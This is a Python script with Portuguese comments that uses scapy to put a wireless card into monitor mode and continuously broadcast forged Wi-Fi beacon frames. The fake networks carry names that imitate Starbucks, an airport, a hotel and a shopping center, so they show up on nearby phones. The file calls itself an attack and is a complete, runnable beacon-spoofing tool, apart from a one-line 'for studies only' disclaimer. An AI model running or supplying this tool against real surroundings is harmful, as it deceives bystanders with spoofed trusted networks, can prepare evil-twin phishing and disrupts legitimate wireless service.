# 💾 Salvar como: redes_bodhi.py
import os
import time
import subprocess
from scapy.all import *
from scapy.layers.dot11 import Dot11, Dot11Beacon, Dot11Elt, RadioTap
import threading

class RedesBodhi:
    def __init__(self, interface="wlan0"):
        self.interface = interface
        self.running = False
        
    def check_root(self):
        """Verifica se é root"""
        if os.geteuid() != 0:
            print("❌ Execute como sudo!")
            exit(1)
            
    def setup_monitor_mode(self):
        """Configura modo monitor"""
        try:
            print(f"[+] Parando {self.interface}...")
            os.system(f"sudo ip link set {self.interface} down")
            
            print(f"[+] Configurando modo monitor...")
            os.system(f"sudo iwconfig {self.interface} mode monitor")
            
            print(f"[+] Ativando {self.interface}...")
            os.system(f"sudo ip link set {self.interface} up")
            
            print("✅ Modo monitor ativado!")
            return True
            
        except Exception as e:
            print(f"❌ Erro: {e}")
            return False

    def create_beacon(self, ssid):
        """Cria pacote beacon"""
        dot11 = Dot11(type=0, subtype=8, addr1="ff:ff:ff:ff:ff:ff",
                     addr2="22:22:22:22:22:22", addr3="22:22:22:22:22:22")
        beacon = Dot11Beacon(cap="ESS+privacy")
        essid = Dot11Elt(ID="SSID", info=ssid, len=len(ssid))
        
        return RadioTap()/dot11/beacon/essid

    def broadcast_ssid(self, ssid):
        """Faz broadcast de uma rede"""
        packet = self.create_beacon(ssid)
        print(f"[+] Transmitindo: {ssid}")
        
        while self.running:
            sendp(packet, iface=self.interface, verbose=0)
            time.sleep(0.1)

    def start_attack(self):
        """Inicia o ataque"""
        self.check_root()
        
        if not self.setup_monitor_mode():
            return
            
        self.running = True
        threads = []
        
        redes = [
            "Free_WiFi_Bodhi",
            "Airport_Free_Network",
            "Starbucks_Guest",
            "Shopping_Center_Free",
            "Hotel_Guest_WiFi"
        ]
        
        print("🔥 INICIANDO REDES FALSAS!")
        print("📱 Deve aparecer no celular em 10-30 segundos...")
        
        for ssid in redes:
            t = threading.Thread(target=self.broadcast_ssid, args=(ssid,))
            t.daemon = True
            threads.append(t)
            t.start()
        
        try:
            input("\n⏹️  Pressione ENTER para parar...\n")
        except:
            pass
        finally:
            self.running = False
            print("🛑 Parando transmissão...")
            os.system("sudo service network-manager start")

# 🚀 EXECUTAR
if __name__ == "__main__":
    print("🎯 Redes Falsas no Bodhi Linux")
    print("⚠️  Use apenas para estudos!")
    
    # 🔧 Substituir "wlan0" pelo nome da sua interface
    attack = RedesBodhi("wlan0")
    attack.start_attack()